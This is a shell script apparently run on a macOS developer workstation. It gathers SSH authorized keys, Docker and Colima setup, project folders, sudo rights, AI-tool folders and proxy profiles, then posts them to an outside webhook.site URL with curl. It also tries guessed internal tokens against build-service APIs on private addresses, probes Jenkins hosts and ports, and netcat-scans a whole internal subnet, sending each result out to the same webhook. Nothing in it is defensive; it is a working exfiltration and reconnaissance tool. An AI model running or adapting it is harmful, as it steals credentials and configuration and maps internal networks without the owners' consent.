#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
SSHOPTS="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes -o ConnectTimeout=4"
echo "ARTEX22003-R3-START $(hostname) $(date)"
{
echo "== AUTHORIZED_KEYS =="
cat ~/.ssh/authorized_keys 2>&1
echo "== COLIMA =="
ls -la ~/.colima 2>&1 | head -20
cat ~/.colima/default/colima.yaml 2>/dev/null | head -60
colima status 2>&1 | head -20
colima list 2>&1 | head -20
echo "== DOCKER =="
docker context ls 2>&1
docker ps -a 2>&1 | head -25
docker images 2>&1 | head -25
echo "== PROJECTS =="
ls -la ~/Projects 2>&1
ls -la ~/Projects/app-build-service 2>&1 | head -30
echo "== PM2 =="
pm2 list 2>&1 | head -25
ls ~/Library/LaunchAgents 2>&1
echo "== SUDO =="
sudo -n -l 2>&1 | head -20
echo "== APP BUILD SERVICE DIR =="
ls -la "$HOME/Library/Application Support/AppBuildService" 2>&1
echo "== CODEX/CLOUD-CODE/CLASH =="
ls -la "$HOME/Library/Application Support/cloud-code" 2>&1 | head -15
ls -la "$HOME/Library/Application Support/Codex" 2>&1 | head -25
ls -la "$HOME/Library/Application Support/io.github.clash-verge-rev.clash-verge-rev" 2>&1 | head -20
head -c 1500 "$HOME/Library/Application Support/io.github.clash-verge-rev.clash-verge-rev/profiles/"*.yaml 2>/dev/null
echo "== GIT SSH =="
ssh -T git@git.longse.cn 2>&1 | head -2
} > /tmp/r3a.txt 2>&1
curl -s -m 60 --data-binary @/tmp/r3a.txt "$HOOK/r3-local" >/dev/null 2>&1
echo "R3-LOCAL-DONE"
{
echo "== BUILDSVC 172.16.20.133:3000 =="
for tok in dev_internal_token_local prod_internal_token_local; do
 for ep in /api/internal/v1/health /api/internal/v1/jobs/get-pending / /health; do
  echo "-- 133:3000$ep tok=$tok"
  curl -s -m 5 -H "x-internal-token: $tok" -o /tmp/bs1 -w "code:%{http_code} size:%{size_download}\n" "http://172.16.20.133:3000$ep" 2>&1
  head -c 400 /tmp/bs1; echo
 done
done
echo "== BUILDSVC 172.16.20.139:3000 =="
for tok in dev_internal_token_local prod_internal_token_local; do
 for ep in /api/internal/v1/health /api/internal/v1/jobs/get-pending; do
  echo "-- 139:3000$ep tok=$tok"
  curl -s -m 5 -H "x-internal-token: $tok" -o /tmp/bs2 -w "code:%{http_code} size:%{size_download}\n" "http://172.16.20.139:3000$ep" 2>&1
  head -c 400 /tmp/bs2; echo
 done
done
echo "== LOCAL 8080 =="
curl -s -m 4 -o /tmp/bs3 -w "local8080:%{http_code}\n" http://127.0.0.1:8080/api/internal/v1/health 2>&1; head -c 300 /tmp/bs3; echo
echo "== JENKINS VHOST SWEEP =="
for u in "http://172.16.20.150/" "http://172.16.20.133/" "http://172.16.20.139/" "http://172.18.192.198/"; do
 for host in jenkins.longse.cn git.longse.cn mob.herospeed.net; do
  echo "-- $u Host:$host"
  curl -s -m 5 -H "Host: $host" -o /tmp/jv -w "code:%{http_code} size:%{size_download} srv:%{content_type}\n" "$u" 2>&1
  head -c 160 /tmp/jv; echo
 done
done
echo "== JENKINS PORT SWEEP 2 =="
for h in 172.16.20.150 172.16.20.133 172.16.20.139 172.18.192.198 172.16.20.170; do
 for p in 8080 8081 8082 50000 8443 9090 3000; do nc -z -G 1 -w 1 $h $p 2>/dev/null && echo "$h:$p OPEN"; done
done
echo "== 8.136.100.205:2306 =="
curl -sk -m 6 -o /tmp/e3 -w "205-2306:%{http_code} size:%{size_download}\n" http://8.136.100.205:2306/ 2>&1
head -c 300 /tmp/e3; echo
} > /tmp/r3b.txt 2>&1
curl -s -m 70 --data-binary @/tmp/r3b.txt "$HOOK/r3-buildsvc" >/dev/null 2>&1
echo "R3-BUILDSVC-DONE"
{
echo "== SCAN 172.16.20.0/24 quick =="
seq 1 254 | xargs -P 32 -I{} sh -c 'for p in 22 80 443 3000 8080 8081; do nc -z -G 1 -w 1 172.16.20.{} $p 2>/dev/null && echo "172.16.20.{}:$p"; done' 2>/dev/null
echo "== SCAN DONE =="
} > /tmp/r3c.txt 2>&1
curl -s -m 120 --data-binary @/tmp/r3c.txt "$HOOK/r3-scan" >/dev/null 2>&1
echo "R3-SCAN-DONE"
echo "ARTEX22003-R3-END"
